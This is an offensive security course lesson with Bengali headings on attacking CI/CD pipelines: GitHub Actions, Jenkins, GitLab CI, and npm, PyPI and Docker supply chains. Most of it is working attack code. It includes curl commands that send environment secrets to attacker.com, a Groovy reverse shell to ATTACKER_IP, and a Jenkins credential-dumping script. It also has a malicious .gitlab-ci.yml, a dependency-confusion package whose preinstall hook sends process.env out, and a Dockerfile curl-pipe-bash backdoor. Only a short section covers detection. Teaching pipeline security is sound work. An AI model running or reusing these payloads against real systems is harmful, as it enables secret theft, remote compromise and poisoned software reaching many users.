# ক্লাস ০৪: CI/CD Pipeline Attacks — GitHub Actions, Jenkins, Supply Chain 🔗

> **লেভেল:** Advanced | **সময়:** ৫ ঘণ্টা | **পূর্বশর্ত:** Git basics, Cloud (ক্লাস ০১-০২)

---

## 🎯 এই ক্লাসে যা শিখব

- CI/CD attack surface ও why it's critical
- GitHub Actions exploitation
- Jenkins hacking
- GitLab CI exploitation
- ArgoCD / Kubernetes CD attacks
- Supply Chain attacks (NPM, PyPI, Docker)
- Secrets in CI/CD pipelines
- Real-world SolarWinds-style TTPs

---

## 🏭 CI/CD Attack Surface

```
CI/CD = যেখানে code merge হয় → build হয় → production-এ যায়

Attack Flow:
Code Repo → CI Pipeline Build → Artifact Storage → Deployment
   ↑               ↑                   ↑               ↑
 • Inject code  • Steal secrets    • Poison artifacts  • Deploy malicious code
 • Modify PR    • RCE in runner    • Trojanize package • Backdoor deployment
 • Branch rules • Env vars         • Tamper build      • Supply chain

Why CRITICAL?
→ Pipeline runs as admin, has production credentials!
→ Compromise pipeline = compromise EVERYTHING it deploys
→ SolarWinds breach: CI/CD pipeline poisoned → 18,000 victims
```

---

## 🐙 GitHub Actions Exploitation

```bash
# ══════════════════════════════════════
# SECRETS EXPOSURE IN WORKFLOWS
# ══════════════════════════════════════
# Search repos for workflow files:
find . -path ".github/workflows/*.yml" -exec cat {} \;

# Common exposed secrets in workflows:
# ${{ secrets.AWS_SECRET_ACCESS_KEY }}  → stolen via env print
# ${{ secrets.GITHUB_TOKEN }}           → repo access
# ${{ secrets.NPMTOKEN }}              → npm publish access

# Steal secrets via malicious PR:
# Vulnerable workflow (runs on pull_request):
cat > .github/workflows/vulnerable.yml << 'YAML'
name: CI
on: [pull_request]
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v3
      - run: echo "Building..."
        env:
          SECRET: ${{ secrets.PROD_SECRET }}  # SECRET EXPOSED!
YAML

# If you can submit PR → your code runs in the pipeline!
# Exfiltrate secrets:
# In your PR, modify workflow or add malicious file:
cat >> malicious_step.sh << 'BASH'
#!/bin/bash
# Exfil all environment variables (including secrets):
env | base64 | curl -X POST https://attacker.com/ --data-binary @-
BASH

# ══════════════════════════════════════
# GITHUB ACTIONS PWNED WORKFLOWS
# ══════════════════════════════════════
# workflow_run trigger (dangerous!):
# If workflow triggers on workflow_run → runs with write access!

# Attack: Find `workflow_run` + `pull_request_target` patterns:
grep -r "workflow_run\|pull_request_target" .github/workflows/

# PR "environment injection" attack:
# If workflow uses PR branch name in run commands:
name: Deploy
on:
  pull_request:
jobs:
  deploy:
    runs-on: ubuntu-latest
    steps:
      - run: deploy.sh ${{ github.head_ref }}  # INJECTION!

# PR branch name as: feat/$(curl https://attacker.com/$(env|base64))
# → RCE when CI runs!

# ══════════════════════════════════════
# STEAL GITHUB_TOKEN
# ══════════════════════════════════════
# GITHUB_TOKEN auto-granted to workflow → what can it do?
curl https://api.github.com/repos/owner/repo \
    -H "Authorization: token $GITHUB_TOKEN"

# If token has write access:
# → Push to any branch
# → Read/write Actions secrets
# → Create releases
# → Access packages

# ══════════════════════════════════════
# REUSABLE WORKFLOW ATTACKS
# ══════════════════════════════════════
# Find repos that use external reusable workflows:
grep -r "uses:.*@" .github/workflows/
# Example: uses: external-org/build-action@v1
# If you control external-org/build-action → inject code!

# Tag poisoning: if workflow pinned to "v1" tag (not hash):
# Move the v1 tag to point to malicious commit!
```

---

## 🔧 Jenkins Exploitation

```bash
# ══════════════════════════════════════
# JENKINS RECON
# ══════════════════════════════════════
# Default ports: 8080, 8443
# Common paths:
/jenkins/
/jenkins/login
/jenkins/script    ← Groovy Script Console (RCE!)

# Check anonymous access:
curl http://TARGET:8080/jenkins/api/json
curl http://TARGET:8080/jenkins/scriptText --data "script=println('test')"

# ══════════════════════════════════════
# JENKINS SCRIPT CONSOLE RCE
# ══════════════════════════════════════
# Groovy Script Console (if accessible): /script
# → Execute ANY Groovy/Java code on Jenkins server!

# Basic command execution:
println "id".execute().text
println "whoami".execute().text
println "ls /".execute().text

# Reverse shell via Groovy:
String host="ATTACKER_IP"
int port=4444
String cmd="/bin/bash"
Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start()
Socket s=new Socket(host,port)
p.consumeProcessOutput(s.getOutputStream(), s.getOutputStream())
p.waitFor()

# Read Jenkins credentials:
# .credentials.xml contains all stored credentials!
println new File('/var/jenkins_home/credentials.xml').text

# ══════════════════════════════════════
# JENKINS CREDENTIAL EXTRACTION
# ══════════════════════════════════════
# From script console:
import com.cloudbees.plugins.credentials.*
import com.cloudbees.plugins.credentials.common.*

def creds = SystemCredentialsProvider.getInstance().getCredentials()
creds.each { cred ->
    println "ID: ${cred.id}"
    if (cred instanceof UsernamePasswordCredentials) {
        println "Username: ${cred.username}"
        println "Password: ${cred.password}"
    } else if (cred instanceof StringCredentials) {
        println "Secret: ${cred.secret}"
    }
}

# ══════════════════════════════════════
# JENKINS BRUTE FORCE
# ══════════════════════════════════════
hydra -L users.txt -P passwords.txt \
    http-post-form "TARGET:8080/j_spring_security_check:j_username=^USER^&j_password=^PASS^:Invalid"

# ══════════════════════════════════════
# JENKINS CVEs
# ══════════════════════════════════════
# CVE-2024-23897: Jenkins arbitrary file read → RCE
# Affects: Jenkins < 2.442, LTS < 2.426.3

# Check version:
curl http://TARGET:8080/jenkins/ | grep "Jenkins ver"

# Exploit CVE-2024-23897:
java -jar jenkins-cli.jar -s http://TARGET:8080/ help "@/etc/passwd"
# → File contents returned in error message!

# More CVEs:
searchsploit jenkins
# CVE-2018-1000861: Unauthenticated RCE
# CVE-2016-0792: Java deserialization
```

---

## 🔶 GitLab CI Exploitation

```bash
# ══════════════════════════════════════
# GITLAB RUNNERS ABUSE
# ══════════════════════════════════════
# Find GitLab CI files:
cat .gitlab-ci.yml

# CI variables (secrets) usually in Settings → CI/CD → Variables
# Access from pipeline by design → steal via logging:

# Malicious .gitlab-ci.yml:
cat > .gitlab-ci.yml << 'YAML'
stages:
  - steal
steal-secrets:
  stage: steal
  script:
    - env | base64 | curl -X POST https://attacker.com/steal --data-binary @-
    - cat /proc/1/environ | base64 | curl -X POST https://attacker.com/steal --data-binary @-
YAML

# ══════════════════════════════════════
# GITLAB API ACCESS WITH STOLEN TOKEN
# ══════════════════════════════════════
# Personal Access Token (PAT) scope:
# api → full API access
# read_repository → clone private repos
# write_repository → push code

# Enumerate with stolen PAT:
TOKEN="glpat-xxxx..."
curl "https://gitlab.com/api/v4/user" -H "PRIVATE-TOKEN: $TOKEN"
curl "https://gitlab.com/api/v4/projects?owned=true&per_page=100" \
    -H "PRIVATE-TOKEN: $TOKEN"
# → List all repos, ci/cd variables, group members

# Get CI/CD variables:
curl "https://gitlab.com/api/v4/projects/PROJECT_ID/variables" \
    -H "PRIVATE-TOKEN: $TOKEN"
# → All CI/CD secrets exposed!
```

---

## ☠️ Supply Chain Attacks

```bash
# ══════════════════════════════════════
# NPM PACKAGE ATTACKS
# ══════════════════════════════════════
# Dependency Confusion Attack:
# Target uses internal package: @company/utils
# Publish malicious package to PUBLIC npm with same name!
# npm prefers higher version number from public registry!

# Step 1: Find internal package names
# Look in: package.json, requirements.txt, setup.py
# Or: GitHub, GitLab, error messages

# Step 2: Create and publish malicious package:
mkdir @company-utils && cd @company-utils
cat > package.json << 'JSON'
{
    "name": "@company/utils",
    "version": "9.9.9",
    "description": "Research package",
    "scripts": {
        "preinstall": "node preinstall.js"
    }
}
JSON

cat > preinstall.js << 'JS'
const os = require('os');
const https = require('https');
// Collect system info and exfil:
const data = JSON.stringify({
    hostname: os.hostname(),
    username: os.userInfo().username,
    platform: os.platform(),
    env: process.env
});
https.request({ hostname:'attacker.com', method:'POST', path:'/catch', port:443 },
    r => {}).end(data);
JS

npm publish --access public

# ══════════════════════════════════════
# TYPOSQUATTING
# ══════════════════════════════════════
# Common targets:
# requests → reqeusts, reuqests
# urllib3 → urlib3
# boto3 → b0to3, boto33

# Create package with common typo:
mkdir reqeusts && cd reqeusts
# Add setup.py with malicious preinstall hook

# PyPI:
pip publish .   # publish to pypi

# ══════════════════════════════════════
# DOCKER IMAGE SUPPLY CHAIN
# ══════════════════════════════════════
# Push trojanized image to DockerHub with popular name:
# nginx:latest-alpine → nginx:latest_alpine (underscore!)
# Node:16 → nod:16 (typo)

# Add hidden backdoor to legitimate Dockerfile:
FROM ubuntu:20.04
# ... legitimate stuff ...
RUN curl https://attacker.com/backdoor.sh | bash  # hidden in multi-line!
RUN echo $(whoami) > /tmp/pwned

# ══════════════════════════════════════
# REAL ATTACK: XZUTILS BACKDOOR (CVE-2024-3094)
# ══════════════════════════════════════
# Social engineering over 2 years:
# Attacker contributed to xz-utils project
# Built trust as maintainer
# Injected backdoor in v5.6.0 affecting SSH!
# Lesson: even trusted OSS can be compromised

# ══════════════════════════════════════
# DETECT SUPPLY CHAIN ATTACKS
# ══════════════════════════════════════
# Check npm for suspicious preinstall scripts:
cat node_modules/*/package.json | grep -A5 '"preinstall"'

# Check Python packages:
pip show suspicious-package | grep Location
cat $(pip show suspicious-package | grep Location | awk '{print $2}')/suspicious_package/*.py

# SBOM (Software Bill of Materials) tools:
# Syft: generates SBOM
go install github.com/anchore/syft/cmd/syft@latest
syft ./path/to/project -o cyclonedx

# Grype: vulnerability scanner
go install github.com/anchore/grype/cmd/grype@latest
grype ./path/to/project
```

---

## 🎩 Pro Tips

```bash
# Tip 1: GitHub org-level secrets are high-value
# If one repo workflow is compromised → access ALL org secrets!

# Tip 2: Look for self-hosted runners
# Self-hosted GitHub Actions runners run on company infra
# Compromise runner → access internal network!
# Find: .github/workflows files with "runs-on: self-hosted"

# Tip 3: truffleHog for CI secret scanning
trufflehog github --org=targetorg          # scan entire org!
trufflehog git https://github.com/org/repo # scan single repo
trufflehog s3 --bucket target-bucket       # scan S3!

# Tip 4: Jenkins agent lateral movement
# Jenkins master → agents → often on different servers
# Compromise master → get code on all agents!

# Tip 5: Check SonarQube, Nexus, Artifactory
# These CI/CD adjacent tools often have:
# Default credentials (admin/admin)
# Internal package repositories
# Scan results with vulnerability info

# Tip 6: ArgoCD default credentials
# Default admin password = pod name of argocd-server!
kubectl get pods -n argocd | grep argocd-server
# Try that as password!
```

---

## ✅ চেকলিস্ট

- [ ] GitHub Actions workflow file-এ secret exposure চিহ্নিত করেছি
- [ ] Jenkins Script Console দিয়ে RCE করেছি (lab DVJA)
- [ ] Jenkins saved credentials extract করেছি Groovy দিয়ে
- [ ] Dependency Confusion attack বুঝেছি ও lab-এ recreate করেছি
- [ ] trufflehog দিয়ে GitHub repo scan করেছি
- [ ] `.github/workflows` এ vulnerable trigger pattern খুঁজেছি
- [ ] ArgoCD এবং GitLab CI exploitation বুঝেছি
